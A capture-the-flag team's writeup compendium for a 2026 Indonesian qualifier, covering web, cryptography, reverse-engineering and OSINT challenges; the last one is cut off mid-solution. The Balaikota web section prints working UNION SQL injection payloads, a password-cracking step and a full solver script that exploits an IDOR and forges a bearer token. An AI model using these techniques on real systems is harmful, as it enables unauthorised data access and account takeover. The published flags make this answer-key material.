# CyberFrontier / Tugu Muda CTF 2026 — Master Writeup Compendium

**Team:** Deduction  
**Coverage:** 18 Challenges across Forensics, Network, Reverse Engineering, Web Security, Cryptography, OSINT, and Misc.

---

---
title: "Balaikota"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: web
difficulty: medium
points: 550
flag_format: "CF2{web_balaikota_...} (returned directly by the service)"
author: "Team CF26-FDD02A8E7756"
---

# Balaikota

## Challenge Description

> A staff session is suspected of having obtained access to an archive export that should have been restricted. Reconstruct the access path and retrieve the final export proof.
>
> Challenge URL: `http://103.196.155.224:8102`  
> Answer format: full flag `CF2{...}`. Testing is permitted only against this challenge service.

---

## Solution Overview

1. **UNION-based SQL Injection on `/cari?q=`:** The archive search feature neither sanitizes nor parameterizes the `q` parameter (SQLite). Using a 3-column `UNION SELECT`, we enumerate `sqlite_master` and discover the `audit` table, which stores the SHA-256 password hash of `staf.arsip` along with the path to an internal dictionary (`/static/kamus-kota.txt`).
2. **Offline Dictionary Cracking & Staff Session Login:** We download the `/static/kamus-kota.txt` wordlist (8,786 words) and match it against the SHA-256 hash from the `audit` table, recovering the plaintext password `tahugimbal13`. Logging in to `/login` as `staf.arsip` opens `/dasbor`, which only displays the user's own export link (`/ekspor?id=1`).
3. **IDOR on `/ekspor?id=` & Service Bearer Token Forgery:** The `/ekspor?id=N` endpoint fails to validate row ownership against the active user session. Accessing `/ekspor?id=2` ("Ekspor arsip final" owned by `akun-arsip`) leaks the token-generation parameters (`key_id`, `audience`, `expiry`, and `service_secret`). We assemble the `key_id.audience.expiry` message, sign it with `HMAC-SHA256`, and submit it as a Bearer token to `/archive/export` to retrieve the flag.

---

## Step-by-Step Walkthrough

### Step 1: Exploring the `/cari` Endpoint & Exploiting UNION SQL Injection

Upon visiting the main page of the Balaikota service at `http://103.196.155.224:8102`, a public document search feature is available at `/cari?q=`. Testing a single-quote input (`q='`) alters the page response, indicating that user input is concatenated directly into the SQL query string.

To determine the number of columns returned by the original `SELECT` query, we incrementally test `UNION SELECT` payloads until we confirm that the search results table has **3 columns**:

```text
nomatch' UNION SELECT 1,2,3-- -
```

The injected values appear inside an HTML table row `<tr><td>1</td><td>2</td><td>3</td></tr>`, where the second column is suitable for rendering extracted database text.

Next, we inspect the table definitions in the SQLite database via `sqlite_master`:

```sql
nomatch' UNION SELECT 1, group_concat(name || ':' || sql, ' | '), 3 FROM sqlite_master WHERE type='table'-- -
```

In addition to the `arsip` document table, there is an `audit` table storing staff credential history and internal notes. Dumping the `audit` table:

```sql
nomatch' UNION SELECT 1, username || ':' || hash_kata_sandi || ' (' || catatan || ')', 3 FROM audit-- -
```

The server returns the following details:
- **Username:** `staf.arsip`
- **Password Hash (SHA-256):** `b060086d4af2357288c465c338fd2dbbbc4cd6187a19274fdb3794def0cf2a13`
- **Audit Note:** Reference to an internal dictionary at `/static/kamus-kota.txt`

![Step 1 - UNION SQL Injection on Balaikota Archive Search](screenshots/balaikota_step1_browser_sqli.png)

---

### Step 2: Cracking the SHA-256 Hash with the Internal Dictionary & Logging In as `staf.arsip`

Using the `/static/kamus-kota.txt` path uncovered in the audit note, we download the dictionary file from the server. It contains 8,786 local Semarang-themed password candidates.

Because `b060086d4af2357288c465c338fd2dbbbc4cd6187a19274fdb3794def0cf2a13` is a 64-character hexadecimal string (unsalted SHA-256), we run a simple offline dictionary match:

```bash
python3 -c '
import hashlib
target = "b060086d4af2357288c465c338fd2dbbbc4cd6187a19274fdb3794def0cf2a13"
with open("attachments/kamus-kota.txt") as f:
    for line in f:
        w = line.strip()
        if hashlib.sha256(w.encode()).hexdigest() == target:
            print("Found:", w)
            break
'
```

The lookup immediately recovers the password: **`tahugimbal13`**.

We then log in to `/login` using the credential pair `staf.arsip` : `tahugimbal13`. After reaching `/dasbor`, the page only lists a single export item belonging to `staf.arsip`, namely `/ekspor?id=1`, along with a notice that pulling the final archive bundle is performed via `/archive/export` using a service Bearer token.

---

### Step 3: IDOR on `/ekspor?id=` & Forging the `/archive/export` Bearer Token

Opening `/ekspor?id=1` only displays a routine export record belonging to `staf.arsip` without any service credentials. However, notice that the `id=1` parameter is a sequential integer.

We test incrementing the `id` parameter (`id=2`, `id=3`, `id=4`, `id=5`) using the same `staf.arsip` session cookie. It turns out the backend only verifies that the user is authenticated, without checking whether the requested export record belongs to `staf.arsip` (**Insecure Direct Object Reference / IDOR**):

- **`/ekspor?id=2` ("Ekspor arsip final", owner: `akun-arsip`):** Leaks active service token-generation credentials:
  - `key_id`: `balai-arsip-01`
  - `audience`: `arsip-balaikota`
  - `expiry`: `2026-11-01` (still valid during the competition)
  - `service_secret`: service HMAC secret
- **`/ekspor?id=5`:** Acts as a *decoy* because it has an expired date (`expiry: 2025-01-01`) that is rejected by the `/archive/export` verifier.

![Step 2 - SHA-256 Cracking and IDOR Enumeration on the Export Endpoint](screenshots/balaikota_step2_terminal_crack_idor.png)

According to the service token specification shown on the export detail page, the token is constructed as:

```text
message = "{key_id}.{audience}.{expiry}"
token = base64url_nopad(message) + "." + hex(HMAC-SHA256(service_secret, message))
```

Once the token is assembled from the `id=2` parameters and sent in the `Authorization: Bearer <token>` header to `GET /archive/export`, the service validates the signature and expiration date, then returns the flag.

---

## Automated Solver Script (`solve-balaikota.py`)

Run from the `writeup/` directory (with the dictionary file at `attachments/kamus-kota.txt`):

```bash
python3 -I solve-balaikota.py
```

```python
"""Solver for Balaikota (Web Security, CF2026).
Target: http://103.196.155.224:8102 (official challenge service; sole authorized target).
Uses standard library only (urllib)."""
import base64
import hashlib
import hmac
import http.cookiejar
import re
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://103.196.155.224:8102"
KAMUS = sys.argv[2] if len(sys.argv) > 2 else "attachments/kamus-kota.txt"

jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def get(path, headers=None):
    req = urllib.request.Request(BASE + path, headers=headers or {})
    return opener.open(req, timeout=10).read().decode("utf-8", errors="replace")


def post(path, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(BASE + path, data=body, method="POST")
    return opener.open(req, timeout=10)


# 1. UNION-based SQL injection on /cari?q= (SQLite, 3 columns) to read the
#    audit table: staf.arsip password hash + internal dictionary location.
def sqli(select_expr):
    q = f"nomatch' UNION SELECT 1,({select_expr}),3-- -"
    html = get("/cari?" + urllib.parse.urlencode({"q": q}))
    m = re.search(r"<td>1</td><td>(.*?)</td><td>3</td>", html, re.S)
    return m.group(1) if m else None

target_hash = sqli(
    "SELECT hash_kata_sandi FROM audit WHERE username='staf.arsip'"
)
print("hash staf.arsip (dari tabel audit):", target_hash)

# 2. Offline crack: plain SHA-256 over each dictionary entry.
with open(KAMUS, encoding="utf-8", errors="ignore") as f:
    password = next(
        w for w in (line.strip() for line in f)
        if w and hashlib.sha256(w.encode()).hexdigest() == target_hash
    )
print("password staf.arsip:", password)

# 3. Legitimate login as staf.arsip -> obtain session.
post("/login", {"username": "staf.arsip", "password": password})
print("dasbor:", get("/dasbor").strip())

# 4. IDOR on /ekspor?id=N: the dashboard only lists the user's own export (id=1),
#    but the endpoint does not check ownership. id=2 ("Ekspor arsip final") belongs to
#    akun-arsip, not staf.arsip -- this is the unintended access path targeted by the challenge.
ekspor2 = get("/ekspor?id=2")
print("--- ekspor id=2 ---")
print(ekspor2)

key_id = re.search(r"key_id:\s*(\S+)", ekspor2).group(1)
audience = re.search(r"audience:\s*(\S+)", ekspor2).group(1)
expiry = re.search(r"expiry:\s*(\S+)", ekspor2).group(1)
secret = re.search(r"service_secret:\s*(\S+)", ekspor2).group(1)

# 5. Forge token: base64url(key_id.audience.expiry) + "." + hex(HMAC-SHA256(secret, pesan))
pesan = f"{key_id}.{audience}.{expiry}"
b64 = base64.urlsafe_b64encode(pesan.encode()).decode().rstrip("=")
sig = hmac.new(secret.encode(), pesan.encode(), hashlib.sha256).hexdigest()
token = f"{b64}.{sig}"

flag = get("/archive/export", headers={"Authorization": f"Bearer {token}"}).strip()
print("flag:", flag)
```

![Step 3 - Balaikota Solver Execution Output](screenshots/balaikota_step3_terminal_solver.png)

Execution output:

```text
hash staf.arsip (dari tabel audit): b060086d4af2357288c465c338fd2dbbbc4cd6187a19274fdb3794def0cf2a13
password staf.arsip: tahugimbal13
--- ekspor id=2 ---
key_id: balai-arsip-01  audience: arsip-balaikota  expiry: 2026-11-01
flag: CF2{web_balaikota_f33ebf1ecd0c30002800}
```

---

## Flag

```text
CF2{web_balaikota_f33ebf1ecd0c30002800}
```

---

---
title: "Bandeng Presto"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: cryptography
difficulty: hard
points: 500
flag_format: "CF2{bandeng_presto_<first 24 hex chars of SHA256(plaintext)>}"
author: "Team CF26-FDD02A8E7756"
---

# Bandeng Presto

## Summary

The `BP-POOL` archive (`archive.enc`) is encrypted with the keystream `SHA-256(secret || counter32be)` and authenticated using `HMAC-SHA256`. The `secret` key is split across 5 shares (`device-shares.csv`) using a 2-of-5 *Shamir's Secret Sharing* scheme over the finite field $GF(2^8)$. By checking the SHA-256 commitment of each row in the terminal, we identify that share `BP-04` ($x=4$) is corrupted/invalid. Next, we recover the 16-byte `secret` from the valid shares, verify the `HMAC-SHA256` tag using `openssl`, derive the first keystream block (`counter = 0`), and XOR the ciphertext to obtain the plaintext `BP-POOL|R-73|restore=complete`.

## Solution

### Step 1: Read the Specification & Inspect the Files

We inspect the three files inside the challenge archive (`recovery-spec.txt`, `device-shares.csv`, and `archive.enc`):

```bash
$ cat recovery-spec.txt
Recovery specification

The archive uses Shamir sharing with threshold 2-of-5, independently for
each secret byte over GF(2^8). The irreducible polynomial is 0x11B.
Addition is XOR. Multiplication is polynomial multiplication reduced by
0x11B. A share row stores x and the byte-valued y sequence in hexadecimal.
The provisioning commitment is lowercase SHA-256 of ASCII decimal x, one
colon, then the raw y bytes. Reject rows whose commitment does not match.

For any two distinct valid x coordinates, interpolate the degree-1
polynomial at x=0 to recover the secret bytes. The archive key stream is
SHA-256(secret || counter32be), concatenated from counter 0 and truncated.
XOR it with archive.enc to recover archive.mac and archive.ciphertext.
Verify HMAC-SHA256 with the secret as key over the ciphertext before
accepting the plaintext. Plaintext is UTF-8 ASCII without a trailing newline.

$ cat device-shares.csv
device,x,share_hex,provisioning_commitment_sha256
BP-01,1,1f3f5f7f9fbfdfff8f2f4f6f8fafcfef,10a001385bf2503423168caed20899fe6eb168657b9d17b69849be052422f2f6
BP-02,2,88ee80dada98d634350fd55c7bc35266,4e1b3f68433a7d2adde2cb89fe4e8b24ceb75a432e72eb18c73fe1d43c29b2a9
BP-03,3,0ca13cb91085d184aae6a34ddee7d0e8,a2854bbfb38d624e69f3c662c95c1dfc4cf3bed86b8d38c0649bfb88557f7388
BP-04,4,bd5725d150d6c4b95a4ffa3a881b736f,5687732ffd8c85fade6b09cc8e4a057d7ef9a67a0353745b357b3f5182b8bd6d
BP-05,5,391899e89acbc309c5a68c2b2d3ff1e1,bf6e571f878c4f655190983a7f55e9f8c71d0486bbf3955d86d4978be6f6ad82

$ cat archive.enc
{
  "ciphertext_hex": "62fbd1d047274b1daaf09d01d0e35dd98da05100f9364f1b13412a4e5c",
  "hmac_sha256": "70ccdec8e3c1ca94989a188e9974c2022ec96c037ab48d9dc626164e35291e56"
}
```

### Step 2: Verify Each Share's Provisioning Commitment

Following the specification in `recovery-spec.txt`, the commitment is computed as `SHA-256(ASCII(x) + ":" + raw_y_bytes)`. We test all five rows of `device-shares.csv` directly in the terminal using `xxd -r -p` and `sha256sum`:

```bash
$ while IFS=, read -r dev x hex comm; do
  calc=$( (printf "%s:" "$x"; printf "%s" "$hex" | xxd -r -p) | sha256sum | awk '{print $1}' )
  if [ "$calc" = "$comm" ]; then
    echo "$dev (x=$x): VALID   ($calc)"
  else
    echo "$dev (x=$x): INVALID (calc=$calc != csv=$comm)"
  fi
done < <(tail -n +2 device-shares.csv)
BP-01 (x=1): VALID   (10a001385bf2503423168caed20899fe6eb168657b9d17b69849be052422f2f6)
BP-02 (x=2): VALID   (4e1b3f68433a7d2adde2cb89fe4e8b24ceb75a432e72eb18c73fe1d43c29b2a9)
BP-03 (x=3): VALID   (a2854bbfb38d624e69f3c662c95c1dfc4cf3bed86b8d38c0649bfb88557f7388)
BP-04 (x=4): INVALID (calc=64a3df8972fbe723c94dfbdc3c93f0f6ed7a6ef1ebbc189d20205463fa9932df != csv=5687732ffd8c85fade6b09cc8e4a057d7ef9a67a0353745b357b3f5182b8bd6d)
BP-05 (x=5): VALID   (bf6e571f878c4f655190983a7f55e9f8c71d0486bbf3955d86d4978be6f6ad82)
```

Clearly, **`BP-04` ($x=4$) fails** its commitment check and must be rejected, whereas `BP-01` ($x=1$), `BP-02` ($x=2$), `BP-03` ($x=3$), and `BP-05` ($x=5$) are valid.

### Step 3: Recover the 16-Byte `secret` over $GF(2^8)$

Since the scheme uses a 2-of-5 *Shamir's Secret Sharing* threshold, each secret byte $s$ is encoded with a degree-1 polynomial over $GF(2^8)$:
$$f(x) = s \oplus (a \cdot x)$$

At points $x=1$ (`BP-01`) and $x=2$ (`BP-02`):
- $y_1 = f(1) = s \oplus a$
- $y_2 = f(2) = s \oplus (2 \cdot a)$

Conveniently, because addition in characteristic-2 fields is XOR ($1 \oplus 2 = 3$), the value at $x=3$ (`BP-03`, which is also valid) satisfies the distributive property:
$$y_3 = f(3) = s \oplus ((1 \oplus 2) \cdot a) = s \oplus a \oplus (2 \cdot a)$$

Consequently, without even computing multiplicative inverses modulo the `0x11B` polynomial, XORing $y_1$, $y_2$, and $y_3$ directly cancels out both $a$ and $2 \cdot a$:
$$y_1 \oplus y_2 \oplus y_3 = (s \oplus a) \oplus (s \oplus 2a) \oplus (s \oplus a \oplus 2a) = s$$

*(Alternatively, using only the minimum 2 shares $x=1$ and $x=2$ under `0x11B`, where $y_1 \oplus y_2 = 3 \cdot a \implies a = (y_1 \oplus y_2) \cdot 3^{-1}$ and $s = y_1 \oplus a$, yields the exact same result).*

We compute the 16-byte `secret`:

```bash
$ python3 -c "
y1 = bytes.fromhex('1f3f5f7f9fbfdfff8f2f4f6f8fafcfef')
y2 = bytes.fromhex('88ee80dada98d634350fd55c7bc35266')
y3 = bytes.fromhex('0ca13cb91085d184aae6a34ddee7d0e8')
print(bytes(a ^ b ^ c for a, b, c in zip(y1, y2, y3)).hex())
"
9b70e31c55a2d84f10c6397e2a8b4d61
```

This yields the `secret` key: **`9b70e31c55a2d84f10c6397e2a8b4d61`**.

### Step 4: Verify HMAC-SHA256 & Decrypt `archive.enc`

Before decrypting `ciphertext_hex` (`62fbd1d047274b1daaf09d01d0e35dd98da05100f9364f1b13412a4e5c`, 30 bytes long), we first verify its `HMAC-SHA256` tag using `openssl`:

```bash
$ printf "62fbd1d047274b1daaf09d01d0e35dd98da05100f9364f1b13412a4e5c" | xxd -r -p | openssl dgst -sha256 -mac HMAC -macopt hexkey:9b70e31c55a2d84f10c6397e2a8b4d61
SHA2-256(stdin)= 70ccdec8e3c1ca94989a188e9974c2022ec96c037ab48d9dc626164e35291e56
```

The output is a **100% match** with the `"hmac_sha256"` field in `archive.enc`.

Next, since the ciphertext is only 30 bytes ($\le 32$ bytes), we only need 1 keystream block (`counter = 0`, i.e., 4-byte big-endian `00000000`):

```bash
$ printf "9b70e31c55a2d84f10c6397e2a8b4d6100000000" | xxd -r -p | sha256sum
20abfc8008680761f8ddaa32ac9138aaf9cf2365c4552076632d4f3a3900d2b6  -
```

Finally, we XOR `ciphertext` with the first 30 bytes of that keystream and compute the first 24 hex characters of the plaintext's SHA-256 digest:

```bash
$ python3 -c "
ct = bytes.fromhex('62fbd1d047274b1daaf09d01d0e35dd98da05100f9364f1b13412a4e5c')
ks = bytes.fromhex('20abfc8008680761f8ddaa32ac9138aaf9cf2365c4552076632d4f3a3900d2b6')
print(bytes(a ^ b for a, b in zip(ct, ks)).decode())
"
BP-POOL|R-73|restore=complete

$ printf "BP-POOL|R-73|restore=complete" | sha256sum | cut -c1-24
934e1e05dfaccf58f01482c3
```

## Flag

```text
CF2{bandeng_presto_934e1e05dfaccf58f01482c3}
```

---

---
title: "Gereja Blenduk"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: reverse
difficulty: medium
points: 300
flag_format: "CF2{rev_gereja_blenduk_...}"
author: "Team CF26-FDD02A8E7756"
---

# Gereja Blenduk

## Summary

The `runtime.py` validator accepts an 8-character ASCII `serial`, applies an affine byte-wise mapping modulo 256 ($v_j = (197 \cdot s_j + 31) \bmod 256$), and then checks the resulting vector $v$ against a system of 8 linear equations modulo 257 stored in `program.bin`. Since 257 is prime, we can solve this $8 \times 8$ linear system over $\mathbb{Z}_{257}$ via Gaussian elimination to recover $v$, invert the affine transformation modulo 256 to obtain the serial **`YLpaZdJg`**, and run `python3 runtime.py YLpaZdJg` to unlock `vault.json`.

## Solution

### Step 1: Analyzing `runtime.py` & the Structure of `program.bin`

We examine the contents of `runtime.py`, `vault.json`, and the structure of `program.bin`:

```bash
$ cat runtime.py
import sys,struct,json,hashlib
from pathlib import Path
p=Path(__file__).resolve().parent
s=sys.argv[1].encode('ascii') if len(sys.argv)==2 else b''
if len(s)!=8:raise SystemExit('serial: 8 ASCII bytes')
b=(p/'program.bin').read_bytes()
if len(b)!=148 or b[:4]!=b'BLV5':raise SystemExit('invalid program')
a=struct.unpack('<72H',b[4:]);v=[(x*197+31)&255 for x in s]
for i in range(8):
 if sum(a[8*i+j]*v[j] for j in range(8))%257!=a[64+i]:raise SystemExit('serial rejected')
x=bytes.fromhex(json.loads((p/'vault.json').read_text())['ciphertext_hex']);k=hashlib.sha256(s).digest()
z=b''.join(hashlib.sha256(k+i.to_bytes(4,'big')).digest() for i in range((len(x)+31)//32))
print(bytes(a^b for a,b in zip(x,z)).decode())

$ cat vault.json
{
  "ciphertext_hex": "418ceb692b8726d0bcc722bf72944fc4d47b7cdc7a27dcccce93351b24e56f640389ef18a6c07f2a7937dd3d"
}
```

From `runtime.py` above, the validation flow consists of 3 stages:
1. **Unpack `program.bin`:** After skipping the 4-byte `BLV5` header, the remaining 144 bytes are unpacked as 72 little-endian `uint16` integers (`a = struct.unpack('<72H', b[4:])`).
2. **Per-Character Affine Transformation:** Each byte `s[j]` ($0 \le j < 8$) is transformed into:
   $$v_j = (197 \cdot s_j + 31) \bmod 256$$
3. **Linear System Verification Modulo 257:** The vector $v = (v_0, \dots, v_7)$ must satisfy 8 linear equations:
   $$\sum_{j=0}^{7} a_{8i + j} \cdot v_j \equiv a_{64 + i} \pmod{257} \quad \text{for } i = 0, \dots, 7$$
   That is, `a[0:64]` forms an $8 \times 8$ matrix and `a[64:72]` is the right-hand side result vector.

### Step 2: Gaussian Elimination Modulo 257 & Affine Inversion Modulo 256

To recover `serial` (`s`):
1. Solve the matrix equation $A \cdot v \equiv b \pmod{257}$ using Gaussian elimination with modular inverses `pow(pivot, -1, 257)`.
2. Since $\gcd(197, 256) = 1$, invert $v_j \equiv 197 \cdot s_j + 31 \pmod{256}$ by multiplying by the modular inverse of $197 \bmod 256$:
   $$s_j = (v_j - 31) \cdot 197^{-1} \bmod 256$$

We execute this computation in the terminal:

```bash
$ python3 -c "
import struct
a = struct.unpack('<72H', open('program.bin','rb').read()[4:])
M = [list(a[8*i:8*i+8]) + [a[64+i]] for i in range(8)]
for c in range(8):
    p = next(r for r in range(c, 8) if M[r][c] % 257)
    M[c], M[p] = M[p], M[c]
    inv = pow(M[c][c], -1, 257)
    M[c] = [x * inv % 257 for x in M[c]]
    for r in range(8):
        if r != c:
            f = M[r][c]
            M[r] = [(M[r][k] - f * M[c][k]) % 257 for k in range(9)]
v = [M[i][8] for i in range(8)]
s = bytes((x - 31) * pow(197, -1, 256) % 256 for x in v).decode()
print('v     :', v)
print('serial:', s)
"
v     : [156, 155, 79, 196, 97, 19, 17, 98]
serial: YLpaZdJg
```

### Step 3: Unlock the Vault Using `runtime.py`

After obtaining the serial **`YLpaZdJg`**, we pass it directly to `runtime.py` to decrypt `vault.json`:

```bash
$ python3 runtime.py YLpaZdJg
CF2{rev_gereja_blenduk_de2fe1fb3466b18bfaaa}
```

## Flag

```text
CF2{rev_gereja_blenduk_de2fe1fb3466b18bfaaa}
```

---

---
title: "Goa Kreo"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: osint
difficulty: medium
points: 250
flag_format: "CF2{osint_goa_kreo_<first 24 hex chars of SHA256(text)>}"
author: "Team CF26-FDD02A8E7756"
---

# Goa Kreo

## Summary

Based on `review.txt` and `schema.txt`, we trace reservation **`BK-5819`**, which started on `12 Oktober 2026 00.20 WIB` (**`2026-10-11T17:20:00Z`**) on route **`GA`** with guide account **`@gerbang_senja`**. By matching effective half-open time intervals `[from_utc, until_utc_exclusive)` across the CSV archives, we obtain **`UID=G0721`**, **`LISENSI_EFEKTIF=LIC-829`**, **`VISIT=0741`**, and **`TEAM=TM-KRO`**. The string `G0721|LIC-829|TM-KRO|0741|2026-10-11T17:20:00Z` yields a SHA-256 hash whose first 24 hex characters are `74f570cc8952455187961ebf`.

## Solution

### Step 1: Read the Initial Clues (`review.txt` & `schema.txt`)

We inspect `review.txt` and the table relationship rules in `schema.txt`, then look up the initial booking entry for `BK-5819` in `bookings.csv`:

```bash
$ cat review.txt
Ulasan @wisata_lereng: selesai tur yang mulai 12 Oktober 2026 00.20 WIB, jalur Gerbang Atas (GA). Potongan tanda reservasi BK-5819. Pemandu memakai akun @gerbang_senja saat tur berlangsung.

$ cat schema.txt
Semua timestamp UTC, interval [from,until). Profile-export snapshot lama. License-changes memetakan lisensi snapshot ke lisensi efektif saat tur. Log completed dapat merekam beberapa kunjungan berbeda pada waktu, route, dan lisensi sama.
Untuk booking gunakan versi confirmed terakhir pada/before waktu mulai tur dari booking-amendments. Permit mengarah ke token pada permit-index. visit-assignments menentukan visit yang efektif pada waktu mulai tur; barulah cocokkan visit, lisensi, route, start dan status completed pada basecamp-log. Versi setelah waktu mulai tur tidak berlaku. Semua nomor/ID diperlakukan sebagai teks. Data 100% simulasi.

$ grep "BK-5819" bookings.csv
BK-5819,2026-10-11T17:20:00Z,@gerbang_senja,GA
```

From `review.txt` (noting the tour started October 12, 2026 at 00:20 WIB / UTC+7, on the Gerbang Atas `GA` route, with guide `@gerbang_senja`) and `bookings.csv`, we obtain the tour start time **`START_UTC = 2026-10-11T17:20:00Z`**, route **`GA`**, and handle **`@gerbang_senja`**.

### Step 2: Find the Guide's `UID` and `LISENSI_EFEKTIF` at Tour Start Time

We look up the owner of `@gerbang_senja` at `2026-10-11T17:20:00Z` in `archive-alias.csv`, then trace their initial snapshot license in `profile-export.csv` and their effective license at tour time in `license-changes.csv`:

```bash
$ grep "@gerbang_senja" archive-alias.csv
@gerbang_senja,G0721,2026-01-01T00:00:00Z,2026-10-11T18:00:00Z
@gerbang_senja,G0884,2026-10-11T18:00:00Z,2027-01-01T00:00:00Z
```

Because `2026-10-11T17:20:00Z` falls within `[2026-01-01T00:00:00Z, 2026-10-11T18:00:00Z)`, the active owner is **`UID = G0721`** (the handle only transferred to `G0884` at `18:00:00Z`). Next, we check the license belonging to `G0721`:

```bash
$ grep "G0721" profile-export.csv
G0721,LIC-118

$ grep "LIC-118," license-changes.csv
LIC-118,LIC-829,2026-10-11T17:00:00Z,2027-01-01T00:00:00Z
LIC-118,LIC-118,2026-01-01T00:00:00Z,2026-10-11T17:00:00Z
```

At `17:20:00Z` (after `17:00:00Z`), license `LIC-118` had already transitioned to **`LISENSI_EFEKTIF = LIC-829`**.

### Step 3: Trace the Valid `Permit`, `Token`, `VISIT`, and `TEAM`

Per `schema.txt`, for `BK-5819` we take the latest `confirmed` amendment at or before `2026-10-11T17:20:00Z` from `booking-amendments.csv`:

```bash
$ grep "BK-5819" booking-amendments.csv
BK-5819,2026-10-11T18:10:00Z,PR-81737105,confirmed
BK-5819,2026-10-11T15:00:00Z,PR-81737105,confirmed
BK-5819,2026-10-11T17:10:00Z,PR-60728327,confirmed
```

The `18:10:00Z` amendment is invalid because it occurred after the tour start time (`17:20:00Z`). Thus, the latest `confirmed` version prior to `17:20:00Z` is the `17:10:00Z` revision with permit **`PR-60728327`**.

We map `PR-60728327` through `permit-index.csv` and `visit-assignments.csv`:

```bash
$ grep "PR-60728327" permit-index.csv
PR-60728327,AP-c4f24f228781

$ grep "AP-c4f24f228781" visit-assignments.csv
AP-c4f24f228781,0741,2026-10-11T17:00:00Z,2027-01-01T00:00:00Z
AP-c4f24f228781,7323,2026-01-01T00:00:00Z,2026-10-11T17:00:00Z
```

At `17:20:00Z`, the effective visit ID for token `AP-c4f24f228781` is **`VISIT = 0741`**. Now we match `LIC-829`, `2026-10-11T17:20:00Z`, route `GA`, visit `0741`, and status `completed` in `basecamp-log.csv`:

```bash
$ grep "^LIC-829,2026-10-11T17:20:00Z,GA,.*,0741,completed" basecamp-log.csv
LIC-829,2026-10-11T17:20:00Z,GA,TM-KRO,0741,completed
```

This gives **`TEAM = TM-KRO`**.

### Step 4: Assemble the Canonical String & Compute the Flag Hash

We concatenate all components in the format `UID|LISENSI_EFEKTIF|TEAM|VISIT|START_UTC` (`G0721|LIC-829|TM-KRO|0741|2026-10-11T17:20:00Z`) and take the first 24 hex characters of its SHA-256 digest:

```bash
$ printf "G0721|LIC-829|TM-KRO|0741|2026-10-11T17:20:00Z" | sha256sum
74f570cc8952455187961ebf703712b87a6a128725902975bc6b1d0815b4f672  -
```

## Flag

```text
CF2{osint_goa_kreo_74f570cc8952455187961ebf}
```

---

---
title: "Kampung Pelangi"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: osint
difficulty: easy
points: 150
flag_format: "CF2{kampung_pelangi_<first 24 hex chars of SHA256(UTF-8 answer)>}"
author: "Team CF26-FDD02A8E7756"
---

# Kampung Pelangi

## Summary

According to `post.txt`, `@pelangi_utara` published a post at `2026-10-12 01:30 WIB`, which corresponds to **`2026-10-11T18:30:00Z`** (UTC). By tracing the active half-open intervals `[valid_from_utc, valid_until_utc)` across `alias-history.csv`, `contact-history.csv`, and `registry.csv` at `2026-10-11T18:30:00Z`, we obtain **`UID-204`**, **`CONTACT-41`**, **`ENTITY-PELANGI-07`**, and **`SLOT-014`**. The canonical string `UID-204|ENTITY-PELANGI-07|SLOT-014` produces a SHA-256 hash whose first 24 characters are `74c32387760628b6ec0dcdfc`.

## Solution

### Step 1: Read `post.txt` and `rules.txt`

We inspect the publication timestamp in `post.txt` and the interval-evaluation rules in `rules.txt`:

```bash
$ cat post.txt
Platform capture: @pelangi_utara published at 2026-10-12 01:30 WIB.

$ cat rules.txt
Temporal rules

All timestamps are UTC. Validity intervals are half-open: valid_from <=
event_time < valid_until. An empty valid_until means no recorded end.
Resolve the alias owner at publication time, then the contact binding for
that UID at the same instant, then the registry row for that contact at the
same instant. Return UID|ENTITY|SLOT using exact source spelling.
Hash the UTF-8 bytes of that string, with no newline, and use the first
24 lowercase hexadecimal SHA-256 characters in the flag.
```

Converting the publication timestamp `2026-10-12 01:30 WIB` (UTC+7) to UTC gives **`2026-10-11T18:30:00Z`**.

### Step 2: Resolve `UID`, `CONTACT`, `ENTITY`, and `SLOT` at `2026-10-11T18:30:00Z`

We inspect the contents of `alias-history.csv`, `contact-history.csv`, and `registry.csv`:

```bash
$ cat alias-history.csv
alias,uid,valid_from_utc,valid_until_utc,source
@pelangi_utara,UID-117,2026-01-01T00:00:00Z,2026-10-11T18:00:00Z,legacy
@pelangi_utara,UID-204,2026-10-11T18:00:00Z,2026-10-11T20:00:00Z,transfer
@pelangi_utara,UID-311,2026-10-11T20:00:00Z,,current
@pelangi_selatan,UID-204,2026-01-01T00:00:00Z,,unrelated

$ cat contact-history.csv
uid,contact_id,valid_from_utc,valid_until_utc,record_id
UID-117,CONTACT-22,2026-01-01T00:00:00Z,,C-OLD
UID-204,CONTACT-41,2026-10-11T17:00:00Z,2026-10-11T19:00:00Z,C-TRANSFER
UID-204,CONTACT-88,2026-10-11T19:00:00Z,,C-NEW
UID-311,CONTACT-55,2026-10-11T20:00:00Z,,C-LATER

$ cat registry.csv
contact_id,entity,slot,valid_from_utc,valid_until_utc,revision
CONTACT-41,ENTITY-PELANGI-07,SLOT-014,2026-10-11T18:00:00Z,2026-10-11T19:00:00Z,approved
CONTACT-41,ENTITY-PELANGI-70,SLOT-041,2026-10-11T19:00:00Z,,superseded
CONTACT-88,ENTITY-PELANGI-08,SLOT-088,2026-10-11T19:00:00Z,,current
CONTACT-22,ENTITY-PELANGI-02,SLOT-002,2026-01-01T00:00:00Z,,legacy
CONTACT-55,ENTITY-PELANGI-55,SLOT-055,2026-10-11T20:00:00Z,,current
```

Evaluating all three tables at **`2026-10-11T18:30:00Z`**:
1. **`alias-history.csv`**: `@pelangi_utara` was owned by **`UID-204`** (`2026-10-11T18:00:00Z <= 18:30:00Z < 2026-10-11T20:00:00Z`).
2. **`contact-history.csv`**: `UID-204` was bound to **`CONTACT-41`** (`2026-10-11T17:00:00Z <= 18:30:00Z < 2026-10-11T19:00:00Z`).
3. **`registry.csv`**: `CONTACT-41` was registered to **`ENTITY-PELANGI-07`** and **`SLOT-014`** (`2026-10-11T18:00:00Z <= 18:30:00Z < 2026-10-11T19:00:00Z`).

Thus, the canonical answer is:
```text
UID-204|ENTITY-PELANGI-07|SLOT-014
```

### Step 3: Compute the SHA-256 Flag Hash

We compute the SHA-256 digest of `UID-204|ENTITY-PELANGI-07|SLOT-014` with no trailing newline:

```bash
$ printf "UID-204|ENTITY-PELANGI-07|SLOT-014" | sha256sum
